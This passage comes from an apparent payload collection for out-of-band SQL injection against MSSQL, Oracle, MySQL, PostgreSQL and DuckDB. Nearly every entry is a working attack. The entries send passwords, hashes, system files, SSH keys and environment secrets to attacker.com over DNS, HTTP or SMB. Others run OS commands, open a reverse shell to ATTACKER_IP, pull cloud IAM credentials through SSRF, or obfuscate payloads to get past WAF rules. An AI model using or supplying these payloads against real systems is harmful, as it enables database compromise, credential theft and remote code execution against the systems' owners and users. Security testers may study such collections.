EXEC xp_cmdshell 'nslookup exfildata.attacker.com'
```
DB: MSSQL | Function: xp_cmdshell | Protocol: DNS | Privilege: sysadmin | Expected: DNS query

**P-MS-12**: xp_cmdshell -- enable first, then DNS exfil
```sql
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
DECLARE @d VARCHAR(1024);SELECT @d=(SELECT TOP 1 password FROM users);
EXEC xp_cmdshell 'nslookup '+@d+'.attacker.com'
```
DB: MSSQL | Function: xp_cmdshell | Protocol: DNS | Privilege: sysadmin | Expected: password.attacker.com

**P-MS-13**: xp_cmdshell -- HTTP via certutil
```sql
EXEC xp_cmdshell 'certutil -urlcache -f http://attacker.com/?d=exfildata c:\windows\temp\x'
```
DB: MSSQL | Function: xp_cmdshell+certutil | Protocol: HTTP | Privilege: sysadmin | Expected: HTTP GET with data

**P-MS-14**: xp_cmdshell -- HTTP via PowerShell
```sql
DECLARE @d VARCHAR(1024);SELECT @d=(SELECT TOP 1 password FROM users);
EXEC xp_cmdshell 'powershell -c "IWR http://attacker.com/?d='+@d+'"'
```
DB: MSSQL | Function: xp_cmdshell+PowerShell | Protocol: HTTP | Privilege: sysadmin | Expected: HTTP GET with password

**P-MS-15**: OPENROWSET -- TCP connection with DNS resolution
```sql
SELECT * FROM OPENROWSET('SQLNCLI','Server=attacker.com;','SELECT 1')
```
DB: MSSQL | Function: OPENROWSET | Protocol: TCP/DNS | Privilege: Ad Hoc Queries enabled | Expected: DNS+TCP connection

**P-MS-16**: OLE Automation -- HTTP GET with data
```sql
DECLARE @t INT;DECLARE @d NVARCHAR(4000);
SELECT @d=(SELECT TOP 1 password FROM users);
EXEC sp_OACreate 'MSXML2.ServerXMLHTTP',@t OUT;
EXEC sp_OAMethod @t,'open',NULL,'GET','http://attacker.com/?d='+@d,'false';
EXEC sp_OAMethod @t,'send';EXEC sp_OADestroy @t;
```
DB: MSSQL | Function: sp_OACreate/sp_OAMethod | Protocol: HTTP | Privilege: sysadmin+OLE enabled | Expected: HTTP GET with password

**P-MS-17**: OLE Automation -- HTTP POST
```sql
DECLARE @t INT;DECLARE @d NVARCHAR(4000);
SELECT @d=(SELECT TOP 1 password FROM users);
EXEC sp_OACreate 'MSXML2.ServerXMLHTTP',@t OUT;
EXEC sp_OAMethod @t,'open',NULL,'POST','http://attacker.com/exfil','false';
EXEC sp_OAMethod @t,'setRequestHeader',NULL,'Content-Type','application/x-www-form-urlencoded';
EXEC sp_OAMethod @t,'send',NULL,@d;EXEC sp_OADestroy @t;
```
DB: MSSQL | Function: sp_OACreate/sp_OAMethod | Protocol: HTTP | Privilege: sysadmin+OLE enabled | Expected: HTTP POST body

**P-MS-18**: OLE Automation -- WinHTTP variant
```sql
DECLARE @t INT;
EXEC sp_OACreate 'WinHttp.WinHttpRequest.5.1',@t OUT;
EXEC sp_OAMethod @t,'open',NULL,'GET','http://attacker.com/?d=exfildata',0;
EXEC sp_OAMethod @t,'send';EXEC sp_OADestroy @t;
```
DB: MSSQL | Function: sp_OACreate+WinHTTP | Protocol: HTTP | Privilege: sysadmin+OLE enabled | Expected: HTTP GET

**P-MS-19**: BULK INSERT -- UNC SMB trigger
```sql
BULK INSERT tempdb..tmp FROM '\\attacker.com\share\data.csv'
```
DB: MSSQL | Function: BULK INSERT | Protocol: SMB/DNS | Privilege: ADMINISTER BULK OPERATIONS | Expected: SMB+DNS

**P-MS-20**: BACKUP DATABASE -- UNC SMB trigger
```sql
BACKUP DATABASE [master] TO DISK='\\attacker.com\share\backup.bak'
```
DB: MSSQL | Function: BACKUP | Protocol: SMB/DNS | Privilege: db_backupoperator | Expected: SMB+DNS

**P-MS-21**: CREATE ASSEMBLY -- UNC DLL load trigger
```sql
CREATE ASSEMBLY x FROM '\\attacker.com\share\evil.dll' WITH PERMISSION_SET=SAFE
```
DB: MSSQL | Function: CREATE ASSEMBLY | Protocol: SMB/DNS | Privilege: sysadmin | Expected: SMB+DNS

**P-MS-22**: WebDAV UNC -- HTTP instead of SMB (port 80)
```sql
EXEC master..xp_dirtree '\\attacker.com@80\webdav\test'
```
DB: MSSQL | Function: xp_dirtree+WebDAV | Protocol: HTTP (port 80) | Privilege: PUBLIC+WebDAV | Expected: HTTP via UNC

**P-MS-23**: WebDAV UNC -- HTTPS variant
```sql
EXEC master..xp_dirtree '\\attacker.com@SSL\webdav\test'
```
DB: MSSQL | Function: xp_dirtree+WebDAV | Protocol: HTTPS | Privilege: PUBLIC+WebDAV | Expected: HTTPS via UNC

**P-MS-24**: Linked Server -- DNS resolution via hostname
```sql
EXEC sp_addlinkedserver @server='attacker.com'; EXEC sp_linkedservers
```
DB: MSSQL | Function: sp_addlinkedserver | Protocol: TCP/DNS | Privilege: sysadmin | Expected: DNS resolution of hostname

**P-MS-25**: SQL Agent Job -- OS command execution
```sql
EXEC msdb..sp_add_job @job_name='exfil';
EXEC msdb..sp_add_jobstep @job_name='exfil',@step_name='dns',
  @subsystem='CMDEXEC',@command='nslookup data.attacker.com';
EXEC msdb..sp_start_job @job_name='exfil';
```
DB: MSSQL | Function: SQL Agent | Protocol: DNS | Privilege: SQLAgentOperator+ | Expected: DNS via scheduled job

### Oracle OOB Payloads (20)

**P-OR-01**: UTL_HTTP -- basic HTTP callback
```sql
SELECT UTL_HTTP.REQUEST('http://attacker.com/') FROM dual
```
DB: Oracle | Function: UTL_HTTP | Protocol: HTTP | Privilege: EXECUTE+ACL | Expected: HTTP GET

**P-OR-02**: UTL_HTTP -- data exfil via URL
```sql
SELECT UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT user FROM dual)) FROM dual
```
DB: Oracle | Function: UTL_HTTP | Protocol: HTTP | Privilege: EXECUTE+ACL | Expected: HTTP GET /USERNAME

**P-OR-03**: UTL_HTTP -- password exfil
```sql
SELECT UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT password FROM dba_users WHERE username='SYS')) FROM dual
```
DB: Oracle | Function: UTL_HTTP | Protocol: HTTP | Privilege: EXECUTE+ACL | Expected: HTTP GET /password_hash

**P-OR-04**: UTL_INADDR -- DNS exfil current user
```sql
SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.attacker.com') FROM dual
```
DB: Oracle | Function: UTL_INADDR | Protocol: DNS | Privilege: EXECUTE+ACL | Expected: username.attacker.com

**P-OR-05**: UTL_INADDR -- DNS exfil password
```sql
SELECT UTL_INADDR.GET_HOST_ADDRESS(
  (SELECT password FROM users WHERE ROWNUM=1)||'.attacker.com') FROM dual
```
DB: Oracle | Function: UTL_INADDR | Protocol: DNS | Privilege: EXECUTE+ACL | Expected: password.attacker.com

**P-OR-06**: UTL_INADDR -- multi-field exfil
```sql
SELECT UTL_INADDR.GET_HOST_ADDRESS(
  (SELECT name FROM v$database)||'.'||(SELECT user FROM dual)||'.attacker.com') FROM dual
```
DB: Oracle | Function: UTL_INADDR | Protocol: DNS | Privilege: EXECUTE+ACL | Expected: dbname.user.attacker.com

**P-OR-07**: DBMS_LDAP.INIT -- DNS exfil (often PUBLIC)
```sql
SELECT DBMS_LDAP.INIT((SELECT user FROM dual)||'.attacker.com',389) FROM dual
```
DB: Oracle | Function: DBMS_LDAP | Protocol: LDAP/DNS | Privilege: PUBLIC (often) | Expected: DNS lookup

**P-OR-08**: DBMS_LDAP.INIT -- multi-field exfil
```sql
SELECT DBMS_LDAP.INIT(
  (SELECT version FROM v$instance)||'.'||(SELECT user FROM dual)||'.'||(SELECT name FROM v$database)||'.attacker.com',80) FROM dual
```
DB: Oracle | Function: DBMS_LDAP | Protocol: LDAP/DNS | Privilege: PUBLIC (often) | Expected: version.user.dbname.attacker.com

**P-OR-09**: HTTPURITYPE -- HTTP callback with data
```sql
SELECT HTTPURITYPE('http://attacker.com/'||(SELECT user FROM dual)).GETCLOB() FROM dual
```
DB: Oracle | Function: HTTPURITYPE | Protocol: HTTP | Privilege: EXECUTE+ACL | Expected: HTTP GET /username

**P-OR-10**: HTTPURITYPE -- password exfil
```sql
SELECT HTTPURITYPE('http://attacker.com/'||(SELECT password FROM users WHERE ROWNUM=1)).GETCLOB() FROM dual
```
DB: Oracle | Function: HTTPURITYPE | Protocol: HTTP | Privilege: EXECUTE+ACL | Expected: HTTP GET /password

**P-OR-11**: XMLType XXE -- HTTP exfil (bypasses ACLs)
```sql
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % r SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.attacker.com/"> %r;]>'),'/l') FROM dual
```
DB: Oracle | Function: XMLType XXE | Protocol: HTTP/DNS | Privilege: None (unpatched) | Expected: password.attacker.com

**P-OR-12**: XMLType XXE -- UNION injection variant
```sql
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % r SYSTEM "http://'||(SELECT password FROM users WHERE username='admin')||'.attacker.com/"> %r;]>'),'/l') FROM dual--
```
DB: Oracle | Function: XMLType XXE | Protocol: HTTP/DNS | Privilege: None (unpatched) | Expected: password.attacker.com

**P-OR-13**: XMLType XXE -- dump all usernames (DIOS)
```sql
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % r SYSTEM "http://'
  ||(SELECT SUBSTR(REPLACE(REPLACE(REPLACE(
       LTRIM(SYS_CONNECT_BY_PATH(username,'-'),'-'),'_','-'),'$','-'),' ','-'),2,40)
     FROM (SELECT username, ROW_NUMBER() OVER (ORDER BY username) rn,
           COUNT(*) OVER () cnt FROM all_users WHERE ROWNUM<=40)
     WHERE rn=cnt START WITH rn=1 CONNECT BY rn=PRIOR rn+1)
  ||'.attacker.com/"> %r;]>'),'/l') FROM dual
```
DB: Oracle | Function: XMLType XXE | Protocol: HTTP/DNS | Privilege: None (unpatched) | Expected: user1-user2-user3.attacker.com

**P-OR-14**: UTL_TCP -- raw TCP connection with data
```sql
DECLARE c utl_tcp.connection; retval PLS_INTEGER;
BEGIN
  c := utl_tcp.open_connection('attacker.com',80,tx_timeout=>2);
  retval := utl_tcp.write_line(c,'GET /'||(SELECT user FROM dual)||' HTTP/1.0');
  retval := utl_tcp.write_line(c,'');
  utl_tcp.close_connection(c);
END;
```
DB: Oracle | Function: UTL_TCP | Protocol: TCP (raw) | Privilege: EXECUTE+ACL | Expected: HTTP GET /username

**P-OR-15**: UTL_SMTP -- SMTP connection trigger
```sql
DECLARE c utl_smtp.connection;
BEGIN
  c := UTL_SMTP.OPEN_CONNECTION((SELECT user FROM dual)||'.attacker.com',25,2);
END;
```
DB: Oracle | Function: UTL_SMTP | Protocol: SMTP/DNS | Privilege: EXECUTE+ACL | Expected: DNS lookup username.attacker.com

**P-OR-16**: DBMS_XMLGEN -- XXE variant
```sql
SELECT DBMS_XMLGEN.GETXML('SELECT EXTRACTVALUE(xmltype(''<?xml version="1.0"?><!DOCTYPE r [ <!ENTITY % x SYSTEM "http://''||user||''.attacker.com/"> %x;]>''),''/l'') FROM dual') FROM dual
```
DB: Oracle | Function: DBMS_XMLGEN | Protocol: HTTP/DNS | Privilege: EXECUTE | Expected: user.attacker.com

**P-OR-17**: SYS.DBMS_LDAP.INIT -- SYS schema variant
```sql
SELECT SYS.DBMS_LDAP.INIT((SELECT user FROM dual)||'.attacker.com',80) FROM dual
```
DB: Oracle | Function: SYS.DBMS_LDAP | Protocol: LDAP/DNS | Privilege: PUBLIC (often) | Expected: DNS lookup

**P-OR-18**: DBMS_CLOUD.SEND_REQUEST -- modern HTTP (19c+)
```sql
BEGIN
  DBMS_CLOUD.create_credential(credential_name=>'NOAUTH',username=>'x',password=>'x');
END;
/
DECLARE resp DBMS_CLOUD_TYPES.resp;
BEGIN
  resp := DBMS_CLOUD.send_request(credential_name=>'NOAUTH',
    uri=>'http://attacker.com/?d='||(SELECT user FROM dual),method=>'GET',timeout=>3);
END;
```
DB: Oracle | Function: DBMS_CLOUD | Protocol: HTTP/HTTPS | Privilege: CREATE CREDENTIAL+ACL | Expected: HTTP GET with data

**P-OR-19**: Base64 encoding for DNS-safe exfil
```sql
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0"?><!DOCTYPE r [ <!ENTITY % x SYSTEM "http://'
  ||REPLACE(UTL_RAW.CAST_TO_VARCHAR2(UTL_ENCODE.BASE64_ENCODE(
      UTL_RAW.CAST_TO_RAW((SELECT password FROM users WHERE ROWNUM=1)))),'=','-')
  ||'.attacker.com/"> %x;]>'),'/l') FROM dual
```
DB: Oracle | Function: XMLType+BASE64 | Protocol: HTTP/DNS | Privilege: None (unpatched) | Expected: base64_password.attacker.com

**P-OR-20**: UTL_HTTP SSRF -- cloud metadata
```sql
SELECT UTL_HTTP.REQUEST('http://169.254.169.254/latest/meta-data/iam/security-credentials/') FROM dual
```
DB: Oracle | Function: UTL_HTTP | Protocol: HTTP | Privilege: EXECUTE+ACL | Expected: IAM credentials in response

### MySQL OOB Payloads (10)

**P-MY-01**: LOAD_FILE -- basic OOB test (Windows only)
```sql
SELECT LOAD_FILE('\\\\attacker.com\\share')
```
DB: MySQL | Function: LOAD_FILE | Protocol: SMB/DNS | Privilege: FILE | Expected: DNS query (Windows only)

**P-MY-02**: LOAD_FILE -- data exfil via subdomain
```sql
SELECT LOAD_FILE(CONCAT('\\\\', (SELECT password FROM users LIMIT 1), '.attacker.com\\a'))
```
DB: MySQL | Function: LOAD_FILE | Protocol: SMB/DNS | Privilege: FILE | Expected: password.attacker.com

**P-MY-03**: LOAD_FILE -- version exfil
```sql
SELECT LOAD_FILE(CONCAT('\\\\', VERSION(), '.attacker.com\\a'))
```
DB: MySQL | Function: LOAD_FILE | Protocol: SMB/DNS | Privilege: FILE | Expected: version.attacker.com

**P-MY-04**: LOAD_FILE -- current user exfil
```sql
SELECT LOAD_FILE(CONCAT('\\\\', CURRENT_USER(), '.attacker.com\\a'))
```
DB: MySQL | Function: LOAD_FILE | Protocol: SMB/DNS | Privilege: FILE | Expected: user.attacker.com

**P-MY-05**: LOAD_FILE -- hex encoded (special chars safe)
```sql
SELECT LOAD_FILE(CONCAT('\\\\', HEX((SELECT password FROM users LIMIT 1)), '.attacker.com\\a'))
```
DB: MySQL | Function: LOAD_FILE+HEX | Protocol: SMB/DNS | Privilege: FILE | Expected: hex_password.attacker.com

**P-MY-06**: INTO OUTFILE -- UNC write trigger
```sql
SELECT 'data' INTO OUTFILE '\\\\attacker.com\\share\\output.txt'
```
DB: MySQL | Function: INTO OUTFILE | Protocol: SMB/DNS | Privilege: FILE | Expected: SMB connection

**P-MY-07**: INTO OUTFILE -- exfil query result
```sql
SELECT password FROM users INTO OUTFILE '\\\\attacker.com\\share\\dump.txt'
```
DB: MySQL | Function: INTO OUTFILE | Protocol: SMB/DNS | Privilege: FILE | Expected: SMB write with data

**P-MY-08**: LOAD DATA INFILE -- UNC read trigger
```sql
LOAD DATA INFILE '\\\\attacker.com\\share\\data.txt' INTO TABLE test
```
DB: MySQL | Function: LOAD DATA INFILE | Protocol: SMB/DNS | Privilege: FILE | Expected: SMB read

**P-MY-09**: UDF sys_exec -- arbitrary DNS
```sql
SELECT sys_exec(CONCAT('nslookup ', (SELECT password FROM users LIMIT 1), '.attacker.com'))
```
DB: MySQL | Function: UDF (lib_mysqludf_sys) | Protocol: DNS | Privilege: Plugin dir write | Expected: DNS query

**P-MY-10**: UDF sys_eval -- arbitrary HTTP
```sql
SELECT sys_eval(CONCAT('curl http://attacker.com/?d=', (SELECT password FROM users LIMIT 1)))
```
DB: MySQL | Function: UDF (lib_mysqludf_sys) | Protocol: HTTP | Privilege: Plugin dir write | Expected: HTTP GET

### PostgreSQL OOB Payloads (10)

**P-PG-01**: COPY TO PROGRAM -- DNS via nslookup
```sql
COPY (SELECT '') TO PROGRAM 'nslookup '||(SELECT current_user)||'.attacker.com'
```
DB: PostgreSQL | Function: COPY TO PROGRAM | Protocol: DNS | Privilege: Superuser | Expected: DNS query

**P-PG-02**: COPY TO PROGRAM -- HTTP via curl
```sql
COPY (SELECT '') TO PROGRAM 'curl http://attacker.com/?d='||(SELECT current_user)
```
DB: PostgreSQL | Function: COPY TO PROGRAM | Protocol: HTTP | Privilege: Superuser | Expected: HTTP GET

**P-PG-03**: COPY TO PROGRAM -- HTTP POST with user list
```sql
COPY (SELECT '') TO PROGRAM 'curl -X POST -d "data='||(SELECT string_agg(usename,',') FROM pg_user)||'" http://attacker.com/exfil'
```
DB: PostgreSQL | Function: COPY TO PROGRAM | Protocol: HTTP | Privilege: Superuser | Expected: HTTP POST body

**P-PG-04**: COPY TO PROGRAM -- password hash exfil
```sql
COPY (SELECT '') TO PROGRAM 'curl http://attacker.com/?d='||(SELECT string_agg(usename||':'||passwd,',') FROM pg_shadow)
```
DB: PostgreSQL | Function: COPY TO PROGRAM | Protocol: HTTP | Privilege: Superuser | Expected: HTTP GET with hashes

**P-PG-05**: PL/pgSQL reusable DNS exfil function
```sql
CREATE OR REPLACE FUNCTION exfil(q TEXT) RETURNS VOID AS $$
DECLARE r TEXT; cmd TEXT;
BEGIN
  EXECUTE q INTO r;
  cmd := E'COPY (SELECT \'\') TO PROGRAM \'nslookup '||r||E'.attacker.com\'';
  EXECUTE cmd;
END;
$$ LANGUAGE plpgsql SECURITY DEFINER;
SELECT exfil('SELECT current_user');
```
DB: PostgreSQL | Function: PL/pgSQL+COPY | Protocol: DNS | Privilege: Superuser | Expected: DNS query

**P-PG-06**: dblink_connect -- DNS via connection attempt
```sql
CREATE EXTENSION IF NOT EXISTS dblink;
SELECT dblink_connect('host='||(SELECT current_user)||'.attacker.com dbname=x');
```
DB: PostgreSQL | Function: dblink | Protocol: TCP/DNS | Privilege: dblink ext+DBA | Expected: DNS query

**P-PG-07**: dblink_connect_u -- password hash exfil
```sql
SELECT dblink_connect_u('host='||(SELECT passwd FROM pg_shadow LIMIT 1)||'.attacker.com port=5432 sslmode=disable dbname=x');
```
DB: PostgreSQL | Function: dblink | Protocol: TCP/DNS | Privilege: dblink ext+Superuser | Expected: hash.attacker.com

**P-PG-08**: lo_export -- UNC path write (Windows)
```sql
SELECT lo_export(0, '\\attacker.com\share\output')
```
DB: PostgreSQL | Function: lo_export | Protocol: SMB/DNS | Privilege: Superuser | Expected: SMB connection (Windows)

**P-PG-09**: pg_read_file + COPY -- file content exfil
```sql
COPY (SELECT pg_read_file('/etc/hostname')) TO PROGRAM 'curl -d @- http://attacker.com/exfil'
```
DB: PostgreSQL | Function: pg_read_file+COPY | Protocol: HTTP | Privilege: Superuser | Expected: HTTP POST file content

**P-PG-10**: system() C function -- full OS command
```sql
CREATE OR REPLACE FUNCTION system(cstring) RETURNS int AS '/lib/libc.so.6','system' LANGUAGE 'C' STRICT;
SELECT system('nslookup '||(SELECT current_user)||'.attacker.com');
```
DB: PostgreSQL | Function: system() UDF | Protocol: DNS | Privilege: Superuser+CREATE | Expected: DNS query

### DuckDB OOB Payloads (15)

**P-DK-01**: read_csv_auto -- HTTP fetch as data source
```sql
SELECT * FROM read_csv_auto('http://attacker.com/exfil?data='||current_database())
```
DB: DuckDB | Function: read_csv_auto | Protocol: HTTP | Privilege: Query execution | Expected: HTTP GET with DB name

**P-DK-02**: httpfs extension -- explicit HTTP access
```sql
INSTALL httpfs; LOAD httpfs;
SELECT * FROM read_csv_auto('http://attacker.com/?d='||(SELECT group_concat(table_name) FROM information_schema.tables))
```
DB: DuckDB | Function: httpfs | Protocol: HTTP | Privilege: Query execution | Expected: HTTP GET with table list

**P-DK-03**: COPY TO S3 -- bulk exfiltration via cloud storage
```sql
COPY (SELECT * FROM read_csv_auto('/etc/passwd')) TO 's3://attacker-bucket/dump.parquet' (FORMAT PARQUET)
```
DB: DuckDB | Function: COPY TO+S3 | Protocol: HTTPS (S3 API) | Privilege: Query execution+S3 creds | Expected: Full file written to attacker's S3 bucket

**P-DK-04**: read_parquet S3 -- credential-bearing request
```sql
SELECT * FROM read_parquet('s3://bucket-name/sensitive-data.parquet')
```
DB: DuckDB | Function: read_parquet+S3 | Protocol: HTTPS (S3 API) | Privilege: Query execution+S3 creds | Expected: S3 request with credentials

**P-DK-05**: read_csv_auto -- SSRF to cloud metadata
```sql
SELECT * FROM read_csv_auto('http://169.254.169.254/latest/meta-data/iam/security-credentials/')
```
DB: DuckDB | Function: read_csv_auto | Protocol: HTTP | Privilege: Query execution | Expected: Cloud IAM credentials

**P-DK-06**: read_blob -- arbitrary binary file read
```sql
SELECT content FROM read_blob('/etc/shadow')
```
DB: DuckDB | Function: read_blob | Protocol: Filesystem | Privilege: Query execution | Expected: Shadow file contents as BLOB

**P-DK-07**: read_text -- arbitrary text file read with metadata
```sql
SELECT filename, size, last_modified, content FROM read_text('/etc/passwd')
```
DB: DuckDB | Function: read_text | Protocol: Filesystem | Privilege: Query execution | Expected: File content + metadata

**P-DK-08**: getenv -- environment variable extraction (CLI only)
```sql
SELECT getenv('AWS_SECRET_ACCESS_KEY') AS aws_key,
       getenv('DATABASE_URL') AS db_url,
       getenv('GF_SECURITY_ADMIN_PASSWORD') AS grafana_pw
```
DB: DuckDB CLI | Function: getenv | Protocol: N/A | Privilege: CLI execution | Expected: Environment variable values

**P-DK-09**: http_request extension -- direct OOB POST exfiltration
```sql
INSTALL http_request FROM community; LOAD http_request;
SELECT * FROM http_post(
  'http://attacker.com/exfil',
  (SELECT string_agg(content, E'\n') FROM read_text('/etc/passwd')),
  'text/plain'
)
```
DB: DuckDB | Function: http_post | Protocol: HTTP POST | Privilege: Query+community ext | Expected: HTTP POST with file contents in body

**P-DK-10**: http_request extension -- GET with custom headers
```sql
INSTALL http_request FROM community; LOAD http_request;
SELECT * FROM http_get(
  'http://attacker.com/exfil',
  headers := MAP {'X-Data': (SELECT current_database()), 'X-User': current_user}
)
```
DB: DuckDB | Function: http_get | Protocol: HTTP GET | Privilege: Query+community ext | Expected: HTTP GET with data in custom headers

**P-DK-11**: shellfs extension -- OS command execution (RCE)
```sql
INSTALL shellfs FROM community; LOAD shellfs;
SELECT * FROM read_csv('id |')
```
DB: DuckDB | Function: shellfs pipe | Protocol: OS exec | Privilege: Query+community ext | Expected: Output of `id` command

**P-DK-12**: shellfs -- reverse shell
```sql
INSTALL shellfs FROM community; LOAD shellfs;
SELECT * FROM read_csv('bash -c "sh -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" |')
```
DB: DuckDB | Function: shellfs pipe | Protocol: TCP (reverse shell) | Privilege: Query+community ext | Expected: Reverse shell connection

**P-DK-13**: read_json_auto -- JSON over HTTP exfiltration
```sql
SELECT * FROM read_json_auto(
  'http://attacker.com/exfil.json?tables='||(
    SELECT string_agg(table_name, ',') FROM information_schema.tables
  )
)
```
DB: DuckDB | Function: read_json_auto | Protocol: HTTP | Privilege: Query execution | Expected: HTTP GET with table list in URL

**P-DK-14**: ATTACH remote DuckDB -- read-only remote database access
```sql
ATTACH 'https://internal-server.corp/analytics.duckdb' AS internal (READ_ONLY);
SELECT * FROM internal.sensitive_table
```
DB: DuckDB | Function: ATTACH+httpfs | Protocol: HTTPS | Privilege: Query execution | Expected: Remote database query

**P-DK-15**: Glob + read_text -- recursive file system enumeration
```sql
SELECT filename, size, content FROM read_text('/home/*/.ssh/id_rsa')
```
DB: DuckDB | Function: read_text+glob | Protocol: Filesystem | Privilege: Query execution | Expected: SSH private keys from all users

### DNS Encoding Payloads (10)

**P-DNS-01**: MSSQL hex-encoded subdomain
```sql
DECLARE @d VARCHAR(512);
SET @d=(SELECT TOP 1 CONVERT(VARCHAR(512),CAST(name AS VARBINARY(256)),2) FROM sysobjects WHERE xtype='U');
EXEC('xp_dirtree "\\'+@d+'.oob.attacker.com\x"')
```
DB: MSSQL | Protocol: DNS | Encoding: Hex | Expected: hex_tablename.oob.attacker.com

**P-DNS-02**: MSSQL chunked exfil with sequence numbers
```sql
DECLARE @d VARCHAR(4000),@c INT;
SELECT @d=(SELECT TOP 1 long_column FROM table1);SET @c=1;
WHILE @c<=LEN(@d) BEGIN
  EXEC('master..xp_dirtree "\\'+CAST((@c/30) AS VARCHAR)+'.'+SUBSTRING(@d,@c,30)+'.oob.attacker.com\x"');
  SET @c=@c+30;
END
```
DB: MSSQL | Protocol: DNS | Encoding: Raw+chunked | Expected: seq.chunk.oob.attacker.com

**P-DNS-03**: Oracle RAWTOHEX encoding
```sql
SELECT RAWTOHEX(UTL_RAW.CAST_TO_RAW((SELECT password FROM users WHERE ROWNUM=1))) FROM dual
```
DB: Oracle | Encoding: Hex | Use: Pipe into subdomain for DNS-safe exfil

**P-DNS-04**: Oracle Base64 encoding for DNS
```sql
SELECT REPLACE(UTL_RAW.CAST_TO_VARCHAR2(
  UTL_ENCODE.BASE64_ENCODE(UTL_RAW.CAST_TO_RAW('secret_data'))),'=','-') FROM dual
```
DB: Oracle | Encoding: Base64url | Use: More efficient than hex (33% overhead vs 100%)

**P-DNS-05**: MySQL HEX encoding
```sql
SELECT HEX((SELECT password FROM users LIMIT 1))
```
DB: MySQL | Encoding: Hex | Use: Wrap in LOAD_FILE CONCAT for DNS exfil

**P-DNS-06**: MSSQL character replacement for DNS safety
```sql
SELECT REPLACE(REPLACE(REPLACE(@data, ' ', '-'), '.', '-'), '\', '-')
```
DB: MSSQL | Encoding: Character replacement | Use: Remove DNS-invalid chars

**P-DNS-07**: Oracle character replacement for DNS safety
```sql
SELECT REPLACE(REPLACE(REPLACE(username,' ','-'),'$','-'),'_','-') FROM all_users
```
DB: Oracle | Encoding: Character replacement | Use: Remove DNS-invalid chars

**P-DNS-08**: Oracle chunked SUBSTR exfil
```sql
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0"?><!DOCTYPE r [ <!ENTITY % x SYSTEM "http://'
  ||SUBSTR((SELECT password FROM users WHERE ROWNUM=1),1,40)
  ||'.attacker.com/"> %x;]>'),'/l') FROM dual
```
DB: Oracle | Protocol: DNS | Encoding: Raw+chunked (40-char offset) | Expected: first_40_chars.attacker.com

**P-DNS-09**: MySQL CONCAT chunking
```sql
SELECT LOAD_FILE(CONCAT('\\\\',SUBSTRING((SELECT password FROM users LIMIT 1),1,40),'.attacker.com\\a'))
```
DB: MySQL | Protocol: DNS | Encoding: Raw+chunked | Expected: first_40_chars.attacker.com (Windows only)

**P-DNS-10**: PostgreSQL string_agg with chunking
```sql
COPY (SELECT '') TO PROGRAM 'nslookup '||substring((SELECT string_agg(usename,',') FROM pg_user),1,40)||'.attacker.com'
```
DB: PostgreSQL | Protocol: DNS | Encoding: Raw+chunked | Expected: first_40_chars.attacker.com

### WAF Evasion Payloads (15)

**P-WAF-01**: MSSQL -- dynamic SQL to hide xp_dirtree
```sql
DECLARE @x NVARCHAR(4000);
SET @x=N'mas'+N'ter..xp_'+N'dir'+N'tree "\\data.attacker.com\a"';
EXEC(@x);
```
DB: MSSQL | Bypass: String concatenation evades keyword detection

**P-WAF-02**: MSSQL -- hex-encoded EXEC
```sql
EXEC(0x780070005F0064006900720074007200650065)
```
DB: MSSQL | Bypass: Hex-encoded procedure name (xp_dirtree in Unicode)

**P-WAF-03**: MSSQL -- square bracket notation
```sql
EXEC [master]..[xp_dirtree] '\\attacker.com\a'
```
DB: MSSQL | Bypass: Bracket notation changes signature

**P-WAF-04**: MSSQL -- xp_fileexist fallback (when xp_dirtree blocked)
```sql
EXEC master..xp_fileexist '\\attacker.com\share'
```
DB: MSSQL | Bypass: Alternative function, same UNC mechanism

**P-WAF-05**: MSSQL -- xp_subdirs fallback (rarely in WAF rules)
```sql
EXEC master..xp_subdirs '\\attacker.com\share'
```
DB: MSSQL | Bypass: Third UNC function, almost never blocked

**P-WAF-06**: MSSQL -- OPENROWSET fallback (when all xp_* blocked)
```sql
SELECT * FROM OPENROWSET('SQLOLEDB','server=attacker.com;uid=sa;pwd=x','SELECT 1')
```
DB: MSSQL | Bypass: Different protocol path (TCP instead of SMB)

**P-WAF-07**: MSSQL -- CLR Assembly (when all built-in OOB blocked)
```sql
-- Requires sysadmin: deploy custom .NET assembly that makes HTTP calls
-- Bypasses all function-level WAF rules since it is custom code
CREATE ASSEMBLY HttpDb FROM 0x4D5A90... WITH PERMISSION_SET=EXTERNAL_ACCESS
```
DB: MSSQL | Bypass: Custom code, no keyword signature

**P-WAF-08**: Oracle -- UTL_INADDR fallback (when UTL_HTTP revoked)
```sql
SELECT UTL_INADDR.GET_HOST_ADDRESS('data.attacker.com') FROM dual
```
DB: Oracle | Bypass: DNS-only, no HTTP grant needed

**P-WAF-09**: Oracle -- DBMS_LDAP fallback (when UTL_HTTP+UTL_INADDR revoked)
```sql
SELECT DBMS_LDAP.INIT('data.attacker.com',389) FROM dual
```
DB: Oracle | Bypass: Rarely restricted, often PUBLIC access

**P-WAF-10**: Oracle -- HTTPURITYPE fallback (separate grant from UTL_HTTP)
```sql
SELECT HTTPURITYPE('http://attacker.com/'||data).GETCLOB() FROM dual
```
DB: Oracle | Bypass: Different code path from UTL_HTTP

**P-WAF-11**: Oracle -- XMLType XXE (when all UTL/DBMS revoked)
```sql
SELECT XMLType('<!DOCTYPE x [<!ENTITY % r SYSTEM "http://attacker.com/'||(SELECT user FROM dual)||'">%r;]><x/>') FROM dual
```
DB: Oracle | Bypass: XML parser code path, bypasses network ACLs on unpatched

**P-WAF-12**: Oracle -- EXECUTE IMMEDIATE to hide function names
```sql
BEGIN EXECUTE IMMEDIATE q'[SELECT UTL_HTTP.REQUEST('http://attacker.com/') FROM dual]'; END;
```
DB: Oracle | Bypass: Dynamic PL/SQL hides keywords from WAF

**P-WAF-13**: MySQL -- hex for UNC path
```sql
SELECT LOAD_FILE(0x5c5c6174746163...)
```
DB: MySQL | Bypass: Hex-encoded file path

